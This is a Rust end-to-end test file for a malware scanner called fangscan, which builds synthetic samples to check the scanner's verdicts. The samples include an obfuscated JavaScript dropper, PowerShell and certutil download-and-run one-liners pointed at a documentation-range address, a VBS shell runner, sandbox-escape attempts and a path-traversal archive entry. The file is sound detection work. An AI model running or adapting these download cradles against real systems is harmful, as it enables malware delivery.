//! Reproducible end-to-end tests: every sample is built here, at test time, from code in this file, so a fresh
//! clone can run them with no sample files and nothing is downloaded. They run the real fangscan binary.
//!
//! All samples are synthetic and harmless: nothing in them can run on its own, and every address is 203.0.113.7
//! (reserved for documentation, RFC 5737). They only look like malware to the rules. No real malware is used.
//!
//! What they show: fangscan's verdicts on known-shaped inputs. What they don't: how well it detects real malware
//! (that needs a measured corpus; see docs/TESTING.md).

use std::collections::BTreeMap;
use std::path::{Path, PathBuf};
use std::process::Command;
use std::{env, fs};

struct Scan {
    code: i32,
    /// path (archives: the archive) -> (verdict, score, reason lines)
    flagged: BTreeMap<String, (String, u32, Vec<String>)>,
    /// paths listed as not fully checked, with why
    unchecked: Vec<(String, String)>,
    text: String,
}

fn scan(dir: &Path, sandbox: bool) -> Scan {
    scan_with(dir, sandbox, &[])
}

fn scan_with(dir: &Path, sandbox: bool, vars: &[(&str, &str)]) -> Scan {
    scan_roots(&[dir.to_path_buf()], sandbox, vars)
}

fn scan_roots(roots: &[PathBuf], sandbox: bool, vars: &[(&str, &str)]) -> Scan {
    let home = roots[0].with_extension("home");
    fs::create_dir_all(home.join("fangscan")).unwrap();
    let mut command = Command::new(env!("CARGO_BIN_EXE_fangscan"));
    command.args(roots).env("LOCALAPPDATA", &home).env_remove("FANGSCAN_PASSWORD").envs(vars.iter().copied());
    if !sandbox {
        // No Java on the PATH: JavaScript gets static checks only.
        command.env("PATH", "");
    }
    let out = command.output().expect("can't run fangscan");
    let text = String::from_utf8_lossy(&out.stdout).into_owned();
    let (mut flagged, mut unchecked) = (BTreeMap::new(), Vec::new());
    let (mut current, mut listing): (Option<String>, Option<String>) = (None, None);
    for line in text.lines() {
        if let Some(verdict) = ["LIKELY MALWARE", "SUSPICIOUS"].into_iter().find(|v| line.starts_with(&format!("{v}  score "))) {
            let (score, path) = line[verdict.len() + 8..].split_once("  ").unwrap();
            let path = path.split(" > ").next().unwrap().to_string();
            flagged.entry(path.clone()).or_insert((verdict.to_string(), score.parse().unwrap(), Vec::new()));
            current = Some(path);
        } else if let (Some(path), Some(reason)) = (&current, line.strip_prefix("    +")) {
            flagged.get_mut(path).unwrap().2.push(reason.to_string());
        } else if line.starts_with("NOT FULLY CHECKED") || line.starts_with("NO CHECKS FOR THIS KIND OF FILE") {
            (current, listing) = (None, Some(String::new()));
        } else if let (Some(at), Some(why)) = (&listing, line.strip_prefix("      - ")) {
            unchecked.push((at.clone(), why.to_string()));
        } else if listing.is_some() && line.starts_with("    ") {
            listing = Some(line.trim().to_string());
        } else if line.is_empty() {
            current = None;
        }
    }
    Scan { code: out.status.code().unwrap_or(-1), flagged, unchecked, text }
}

impl Scan {
    fn verdict(&self, path: &Path) -> &str {
        if let Some((verdict, _, _)) = self.flagged.get(&path.display().to_string()) {
            return verdict;
        }
        if self.unchecked(path) { "not fully checked" } else { "clean" }
    }

    fn reasons(&self, path: &Path) -> String {
        self.flagged.get(&path.display().to_string()).map_or(String::new(), |f| f.2.join("\n"))
    }

    fn unchecked(&self, path: &Path) -> bool {
        let p = path.display().to_string();
        self.unchecked.iter().any(|(at, _)| at == &p || at.starts_with(&format!("{p} > ")))
    }
}

fn fresh(test: &str) -> PathBuf {
    let dir = env::temp_dir().join(format!("fangscan-synthetic-{test}-{}", std::process::id()));
    let _ = fs::remove_dir_all(&dir);
    fs::create_dir_all(&dir).unwrap();
    dir
}

#[test]
fn ordinary_file_without_worker_inspection_keeps_its_clean_status() {
    let dir = fresh("ordinary-clean");
    let file = dir.join("notes.txt");
    fs::write(&file, b"ordinary text, no worker required\n").unwrap();
    let scan = scan(&dir, false);
    assert_eq!(scan.code, 0, "{}", scan.text);
    assert_eq!(scan.verdict(&file), "clean");
    assert!(!scan.unchecked(&file), "{}", scan.text);
}

#[test]
fn mixed_scan_reports_unverified_archive_in_desktop_and_dashboard() {
    let dir = fresh("mixed-coverage");
    let ordinary = dir.join("notes.txt");
    let archive = dir.join("bundle.zip");
    let report = dir.with_extension("html");
    fs::write(&ordinary, b"ordinary text").unwrap();
    fs::write(&archive, zip(&[("notes.txt", b"ordinary text")])).unwrap();

    // Exercise a real worker even in release, where the injected empty replies are unavailable.
    let output = Command::new(env!("CARGO_BIN_EXE_fangscan"))
        .arg("--live")
        .arg("--html")
        .arg(&report)
        .arg(&dir)
        .env("LOCALAPPDATA", dir.with_extension("home"))
        .output()
        .unwrap();
    let live = String::from_utf8_lossy(&output.stdout);
    assert_eq!(output.status.code(), Some(3), "{live}");
    let issues: Vec<_> = live.lines().filter(|line| line.starts_with('?')).collect();
    assert_eq!(issues.len(), 1, "{live}");
    assert!(issues[0].starts_with(&format!("?{}|partially scanned: parser-worker coverage", archive.display())), "{live}");

    let html = fs::read_to_string(report).unwrap();
    assert!(html.contains(r#""findings":[],"unchecked":[["#));
    assert!(html.contains(r#""complete":false,"fully_scanned_files":1"#));
    assert!(html.contains(r#""partially_scanned":1"#));
}

#[test]
fn worker_claims_cannot_make_a_flagged_archive_clean() {
    let dir = fresh("worker-empty");
    // The debug worker discards the same detection that a normal scan reports below.
    let sample = zip(&[("invoice.js", dropper().as_bytes())]);
    let control = dir.join("control.zip");
    fs::write(&control, &sample).unwrap();
    let normal = scan(&control, true);
    assert_eq!(normal.verdict(&control), "LIKELY MALWARE", "{}", normal.text);
    assert_eq!(normal.code, 1, "{}", normal.text);
    assert!(normal.unchecked(&control), "{}", normal.text);
    if !cfg!(debug_assertions) {
        return; // Release workers never inject faults.
    }
    for fault in ["clean", "complete"] {
        let file = dir.join(format!("fangscan-worker-{fault}.zip"));
        fs::write(&file, &sample).unwrap();
        let result = scan(&file, true);
        assert!(result.flagged.is_empty(), "{fault}: {}", result.text);
        assert_eq!(result.verdict(&file), "not fully checked", "{fault}: {}", result.text);
        assert!(result.unchecked(&file), "{fault}: {}", result.text);
        assert_eq!(result.code, 3, "{fault}: {}", result.text);
        assert!(result.text.contains("parser-worker coverage could not be independently verified"), "{}", result.text);
    }
}

fn crc32(data: &[u8]) -> u32 {
    let mut crc = !0u32;
    for &b in data {
        crc ^= u32::from(b);
        for _ in 0..8 {
            crc = if crc & 1 == 1 { (crc >> 1) ^ 0xEDB8_8320 } else { crc >> 1 };
        }
    }
    !crc
}

/// A single stored RAR4 member, built without an external archiver.
fn rar4(name: &str, data: &[u8]) -> Vec<u8> {
    let mut out = b"Rar!\x1a\x07\x00".to_vec();
    let mut header = |mut bytes: Vec<u8>| {
        let crc = crc32(&bytes[2..]) as u16;
        bytes[..2].copy_from_slice(&crc.to_le_bytes());
        out.extend(bytes);
    };
    header(vec![0, 0, 0x73, 0, 0, 13, 0, 0, 0, 0, 0, 0, 0]);
    let mut file = vec![0, 0, 0x74, 0, 0x80];
    file.extend(((32 + name.len()) as u16).to_le_bytes());
    file.extend((data.len() as u32).to_le_bytes());
    file.extend((data.len() as u32).to_le_bytes());
    file.push(2);
    file.extend(crc32(data).to_le_bytes());
    file.extend([0, 0, 0x21, 0, 20, 0x30]);
    file.extend((name.len() as u16).to_le_bytes());
    file.extend(0x20u32.to_le_bytes());
    file.extend(name.as_bytes());
    header(file);
    out.extend(data);
    let mut end = [0, 0, 0x7b, 0, 0x40, 7, 0];
    let crc = crc32(&end[2..]) as u16;
    end[..2].copy_from_slice(&crc.to_le_bytes());
    out.extend(end);
    out
}

#[test]
#[cfg(debug_assertions)]
fn actual_parser_worker_is_denied_child_creation() {
    let dir = fresh("worker-child");
    let file = dir.join("fangscan-worker-child.zip");
    fs::write(&file, zip(&[("notes.txt", b"hello")])).unwrap();
    let result = scan(&dir, false);
    assert_eq!(result.code, 3, "{}", result.text);
    assert!(result.text.contains("parser-worker coverage"), "{}", result.text);
}

#[test]
fn archived_script_uses_both_parent_helpers() {
    let dir = fresh("parent-helpers");
    let file = dir.join("bundle.rar");
    fs::write(&file, rar4("invoice.js", dropper().as_bytes())).unwrap();
    let result = scan(&dir, true);
    assert_eq!(result.verdict(&file), "LIKELY MALWARE", "{}", result.text);
    assert!(result.text.contains("JavaScript sandbox:"), "{}", result.text);
    assert!(result.unchecked(&file), "{}", result.text);
    assert_eq!(result.code, 1, "{}", result.text);
}

/// A ZIP with stored (uncompressed) entries, written by hand so the test needs no tool.
fn zip(entries: &[(&str, &[u8])]) -> Vec<u8> {
    let (mut out, mut central) = (Vec::new(), Vec::new());
    for (name, data) in entries {
        let offset = out.len() as u32;
        let header = |sig: u32, central: bool| {
            let mut h = sig.to_le_bytes().to_vec();
            if central {
                h.extend(20u16.to_le_bytes());
            }
            h.extend(20u16.to_le_bytes()); // version needed
            h.extend([0, 0, 0, 0, 0, 0, 0, 0]); // flags, method (stored), time, date
            h.extend(crc32(data).to_le_bytes());
            h.extend((data.len() as u32).to_le_bytes());
            h.extend((data.len() as u32).to_le_bytes());
            h.extend((name.len() as u16).to_le_bytes());
            h.extend(0u16.to_le_bytes()); // extra
            if central {
                h.extend([0; 6]); // comment length, disk, internal attributes
                h.extend(0u32.to_le_bytes()); // external attributes
                h.extend(offset.to_le_bytes());
            }
            h.extend(name.as_bytes());
            h
        };
        out.extend(header(0x0403_4b50, false));
        out.extend(*data);
        central.extend(header(0x0201_4b50, true));
    }
    let start = out.len() as u32;
    out.extend(&central);
    out.extend(0x0605_4b50u32.to_le_bytes());
    out.extend([0, 0, 0, 0]);
    out.extend((entries.len() as u16).to_le_bytes());
    out.extend((entries.len() as u16).to_le_bytes());
    out.extend((central.len() as u32).to_le_bytes());
    out.extend(start.to_le_bytes());
    out.extend(0u16.to_le_bytes());
    out
}

/// The smallest thing Windows would call a program: "MZ", the PE offset at 0x3c, then "PE\0\0" there.
fn pe(extra: &[u8]) -> Vec<u8> {
    let mut pe = vec![0u8; 0x200];
    pe[..2].copy_from_slice(b"MZ");
    pe[0x3c] = 0x40;
    pe[0x40..0x44].copy_from_slice(b"PE\0\0");
    pe.extend_from_slice(extra);
    pe
}

/// A JavaScript look-alike dropper whose only telling words appear after decoding char codes.
fn dropper() -> String {
    let codes: Vec<String> = "new ActiveXObject('WScript.Shell').Run('powershell -w hidden http://203.0.113.7/a')".bytes().map(|b| b.to_string()).collect();
    format!("var c=[{}];eval(String.fromCharCode.apply(null,c));", codes.join(","))
}

#[test]
fn benign_files_stay_clean() {
    let dir = fresh("benign");
    let files: &[(&str, &[u8])] = &[
        ("notes.txt", b"Shopping: milk, eggs, bread.\n"),
        ("cars.csv", b"MZ,make,model\n1,Mazda,MX-5\n"),
        ("app.js", b"function add(a, b) { return a + b; }\nconsole.log(add(1, 2));\n"),
        ("backup.ps1", b"Get-ChildItem C:\\Data | Copy-Item -Destination 'D:\\Backup'\n"),
        ("photo.jpg", b"\xFF\xD8\xFF\xE0\x00\x10JFIF\x00"),
        ("empty.txt", b""),
        ("unknown.xyz", &[0x13, 0x37, 0, 1, 2, 3]),
    ];
    for (name, data) in files {
        fs::write(dir.join(name), data).unwrap();
    }
    fs::write(dir.join("holiday.zip"), zip(&[("day1.txt", b"sunny"), ("day2.csv", b"a,b\n1,2\n")])).unwrap();
    let scan = scan(&dir, true);
    assert!(scan.flagged.is_empty(), "false alarms:\n{}", scan.text);
    assert!(scan.unchecked.iter().any(|(at, why)| at.ends_with("unknown.xyz") && why.starts_with("unsupported:")), "{}", scan.text);
    assert!(scan.unchecked.iter().any(|(at, why)| at.ends_with("photo.jpg") && why.starts_with("unsupported:")), "{}", scan.text);
    assert_eq!(scan.code, 3, "unsupported input must never look clean: {}", scan.text);
}

#[test]
fn a_missing_root_is_reported_as_not_scanned() {
    let root = fresh("missing-root");
    fs::remove_dir_all(&root).unwrap();
    let scan = scan_roots(std::slice::from_ref(&root), true, &[]);
    assert_eq!(scan.code, 3, "{}", scan.text);
    assert!(scan.unchecked.iter().any(|(at, why)| at == &root.display().to_string() && why.starts_with("not scanned:")), "{}", scan.text);
}

#[test]
fn partial_file_reads_are_reported_as_partial() {
    let dir = fresh("partial");
    let (shortcut, text) = (dir.join("large.lnk"), dir.join("large.txt"));
    fs::write(&shortcut, vec![b'a'; 4097]).unwrap();
    fs::write(&text, vec![b'a'; 4097]).unwrap();
    let scan = scan(&dir, false);
    assert_eq!(scan.code, 3, "{}", scan.text);
    assert!(
        scan.unchecked
            .iter()
            .any(|(at, why)| at == &shortcut.display().to_string() && why.starts_with("partially scanned:") && why.contains("content inspection read")),
        "{}",
        scan.text
    );
    // Nothing reads plain text any further, so that is a kind of file without checks, not a check cut short.
    assert!(scan.unchecked.iter().any(|(at, why)| at == &text.display().to_string() && why.starts_with("unsupported:")), "{}", scan.text);
    assert!(scan.text.contains("1 not fully checked"), "{}", scan.text);
}

#[test]
fn padding_an_archive_does_not_hide_what_is_in_it() {
    let dir = fresh("padded");
    let script = dropper();
    // More files than an answer of the parser worker may list, of a kind without checks, and cut-off ones; then a name
    // longer than any text it may hold.
    let names = |ext: &str| (0..2100).map(|i| format!("pad{i}.{ext}")).collect::<Vec<_>>();
    for (file, pads) in [("unknown.zip", names("xyz")), ("photos.zip", names("jpg")), ("long.zip", vec![format!("{}.xyz", "n".repeat(20_000))])] {
        let mut entries: Vec<(&str, &[u8])> = pads.iter().map(|n| (n.as_str(), b"x".as_slice())).collect();
        entries.push(("invoice.js", script.as_bytes()));
        fs::write(dir.join(file), zip(&entries)).unwrap();
    }
    let scan = scan(&dir, true);
    for file in ["unknown.zip", "photos.zip", "long.zip"] {
        assert_eq!(scan.verdict(&dir.join(file)), "LIKELY MALWARE", "{file}:\n{}", scan.text);
    }
    assert!(scan.text.contains("2080 more files in it"), "the padding is not mentioned:\n{}", scan.text);
    assert_eq!(scan.code, 1);
}

#[test]
fn disguised_and_obfuscated_samples_are_flagged() {
    let dir = fresh("suspicious");
    let cases: Vec<(&str, Vec<u8>, &str, &str)> = vec![
        ("invoice.pdf.js", dropper().into_bytes(), "LIKELY MALWARE", "double extension .pdf.js"),
        ("photo.jpg", pe(b""), "LIKELY MALWARE", "program disguised as .jpg"),
        ("report\u{202e}fdp.exe", pe(b""), "LIKELY MALWARE", "right-to-left override"),
        ("update.ps1", b"IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.7/a')\n".to_vec(), "LIKELY MALWARE", "PowerShell web download"),
        (
            "joined.ps1",
            b"$a = 'Net.We'; $b = 'bClient'\n$c = New-Object ($a + $b)\n&('I'+'E'+'X') $c.DownloadString('http://203.0.113.7/j')\n".to_vec(),
            "LIKELY MALWARE",
            "[decoded]",
        ),
        (
            "run.vbs",
            b"Set s = CreateObject(\"WScript.Shell\")\ns.Run \"powershell -w hidden http://203.0.113.7/v\", 0\n".to_vec(),
            "LIKELY MALWARE",
            "runs shell commands",
        ),
        ("tool.bat", b"@echo off\r\npow^ers^hell -enc AAAA\r\ncertutil -urlcache -f http://203.0.113.7/x x.exe\r\n".to_vec(), "LIKELY MALWARE", "certutil"),
        // Not the shadow copy command: antivirus programs block a file holding it before fangscan can read it. That rule
        // is checked in memory, in src/program.rs.
        ("ransom.exe", pe(b"..your files have been encrypted.."), "LIKELY MALWARE", "contains a ransom note"),
    ];
    for (name, data, _, _) in &cases {
        fs::write(dir.join(name), data).unwrap();
    }
    let scan = scan(&dir, true);
    for (name, _, verdict, reason) in &cases {
        let path = dir.join(name);
        assert_eq!(scan.verdict(&path), *verdict, "{name}:\n{}", scan.text);
        assert!(scan.reasons(&path).contains(reason), "{name} should say {reason:?}:\n{}", scan.reasons(&path));
    }
    assert_eq!(scan.code, 1);
}

#[test]
fn archive_edge_cases() {
    let dir = fresh("archives");
    let script = dropper();
    // A script hidden two archives deep, a path that climbs out of its folder, and a nest deeper than fangscan opens.
    let inner = zip(&[("invoice.js", script.as_bytes())]);
    fs::write(dir.join("nested.zip"), zip(&[("docs.zip", &inner)])).unwrap();
    fs::write(dir.join("unsupported.zip"), zip(&[("opaque.xyz", b"synthetic data")])).unwrap();
    fs::write(dir.join("climb.zip"), zip(&[("..\\..\\startup.vbs", b"CreateObject(\"WScript.Shell\").Run \"calc\"\n")])).unwrap();
    let mut deep = zip(&[("a.txt", b"bottom")]);
    for _ in 0..6 {
        deep = zip(&[("next.zip", &deep)]);
    }
    fs::write(dir.join("deep.zip"), &deep).unwrap();
    // Damaged and fake archives: they must be reported as not checked, never passed as clean.
    let mut cut = zip(&[("a.js", script.as_bytes())]);
    cut.truncate(cut.len() / 2);
    fs::write(dir.join("cut.zip"), &cut).unwrap();
    fs::write(dir.join("fake.7z"), b"7z\xBC\xAF\x27\x1C this is not a real 7z archive at all").unwrap();
    fs::write(dir.join("noise.cab"), (0..4096u32).map(|i| (i.wrapping_mul(2_654_435_761) >> 13) as u8).collect::<Vec<u8>>()).unwrap();
    // A header that claims a huge entry: no allocation of that size may happen.
    let mut liar = zip(&[("big.exe", &pe(b""))]);
    liar[18..26].copy_from_slice(&[0xFF; 8]);
    fs::write(dir.join("liar.zip"), &liar).unwrap();

    let scan = scan(&dir, true);
    assert_eq!(scan.verdict(&dir.join("nested.zip")), "LIKELY MALWARE", "{}", scan.text);
    assert!(scan.unchecked(&dir.join("nested.zip")), "worker detection must remain visible with incomplete coverage:\n{}", scan.text);
    assert!(scan.reasons(&dir.join("climb.zip")).contains("tries to unpack outside its folder"), "{}", scan.text);
    assert!(scan.reasons(&dir.join("deep.zip")).contains("more archives inside each other"), "{}", scan.text);
    assert!(scan.unchecked.iter().any(|(at, why)| at.contains("unsupported.zip > opaque.xyz") && why.starts_with("unsupported:")), "{}", scan.text);
    for broken in ["cut.zip", "fake.7z", "noise.cab"] {
        assert!(scan.unchecked(&dir.join(broken)) || scan.verdict(&dir.join(broken)) != "clean", "{broken} passed as clean:\n{}", scan.text);
    }
    assert_eq!(scan.code, 1, "{}", scan.text);
}

#[test]
fn sandbox_attacks_are_contained_and_reported() {
    let dir = fresh("attacks");
    let marker = dir.join("escaped.txt");
    let marker_js = marker.display().to_string().replace('\\', "\\\\");
    fs::write(
        dir.join("escape.js"),
        format!(
            "try {{ java.lang.Runtime.getRuntime().exec('cmd'); }} catch (e) {{}}\n\
             try {{ Packages.java.io.File('{marker_js}').createNewFile(); }} catch (e) {{}}\n\
             new ActiveXObject('Scripting.FileSystemObject').CreateTextFile('{marker_js}');\n\
             new ActiveXObject('WScript.Shell').Run('cmd /c echo x > \"{marker_js}\"');\n\
             while (true) {{}}\n"
        ),
    )
    .unwrap();
    let scan = scan(&dir, true);
    assert!(!marker.exists(), "a sandboxed script wrote to the host");
    let reasons = scan.reasons(&dir.join("escape.js"));
    assert!(reasons.contains("[sandbox] runs shell commands"), "{}", scan.text);
    assert!(reasons.contains("reached for Java, which the sandbox does not have (blocked)"), "{}", scan.text);
}

#[test]
fn a_failing_parser_worker_leaves_the_file_not_fully_checked() {
    // Test builds of the worker misbehave on purpose for files named fangscan-worker-<fault>; release builds can't.
    if !cfg!(debug_assertions) {
        eprintln!("NOT RUN: the worker's test faults exist only in debug builds");
        return;
    }
    let dir = fresh("worker");
    let planted = PathBuf::from(std::env::var_os("USERPROFILE").unwrap()).join("fangscan-worker-escaped.txt");
    let _ = fs::remove_file(&planted);
    fs::write(dir.join("fangscan-worker-escape.zip"), zip(&[("readme.txt", b"hello")])).unwrap();
    let faults = ["crash", "hog", "hang", "garbage", "huge", "deep", "elsewhere", "label", "stale"];
    for fault in faults {
        fs::write(dir.join(format!("fangscan-worker-{fault}.zip")), zip(&[("readme.txt", b"hello")])).unwrap();
    }
    // Checked after the failures, by a new worker: a dropper inside must still be found.
    fs::write(dir.join("zz-after.zip"), zip(&[("invoice.js", dropper().as_bytes())])).unwrap();
    let started = std::time::Instant::now();
    let scan = scan_with(&dir, true, &[("FANGSCAN_WORKER_TIMEOUT", "10")]);
    for fault in faults {
        let file = dir.join(format!("fangscan-worker-{fault}.zip"));
        assert!(scan.unchecked(&file), "{fault}: not reported as not fully checked:\n{}", scan.text);
        assert_eq!(scan.verdict(&file), "not fully checked", "{fault}: {}", scan.text);
    }
    assert_eq!(scan.verdict(&dir.join("zz-after.zip")), "LIKELY MALWARE", "{}", scan.text);
    assert!(scan.text.contains("wrong request number"), "{}", scan.text);
    assert!(scan.text.contains("took longer than 10 s"), "{}", scan.text);
    // A worker taken over can't write to the user's files: its token is write-restricted (see contain::spawn_worker).
    assert!(!planted.exists(), "the worker wrote {}", planted.display());
    assert!(started.elapsed() < std::time::Duration::from_secs(120), "a hung worker held up the scan");
    assert_eq!(scan.code, 1, "{}", scan.text);
}

#[test]
fn without_java_javascript_is_reported_as_not_fully_checked() {
    let dir = fresh("nojava");
    let script = dir.join("odd.js");
    fs::write(&script, dropper()).unwrap();
    let scan = scan(&dir, false);
    // Statically it only shows light signs, so it is not flagged; but it must not pass as checked either.
    if !scan.flagged.contains_key(&script.display().to_string()) {
        assert!(scan.unchecked(&script), "{}", scan.text);
        assert_eq!(scan.code, 3, "nothing flagged, not everything checked: {}", scan.text);
    }
}

#[test]
fn signatures_are_a_signal_not_a_pass() {
    let dir = fresh("signed");
    let notepad = Path::new(r"C:\Windows\System32\notepad.exe");
    if !notepad.exists() {
        return; // not Windows' usual layout: nothing to compare against
    }
    let copy = dir.join("notepad.exe");
    fs::copy(notepad, &copy).unwrap();
    let mut changed = fs::read(notepad).unwrap();
    let middle = changed.len() / 2;
    changed[middle] ^= 1;
    fs::write(dir.join("changed.exe"), &changed).unwrap();
    let scan = scan(&dir, false);
    // A Windows program, out of its folder, is no longer in a catalog: it is unsigned, which alone is not enough.
    assert_eq!(scan.verdict(&copy), "clean", "{}", scan.text);
    assert!(!scan.unchecked(&copy), "a program read to its end is not partly checked:\n{}", scan.text);
    assert_eq!(scan.verdict(&dir.join("changed.exe")), "clean", "{}", scan.text);
}
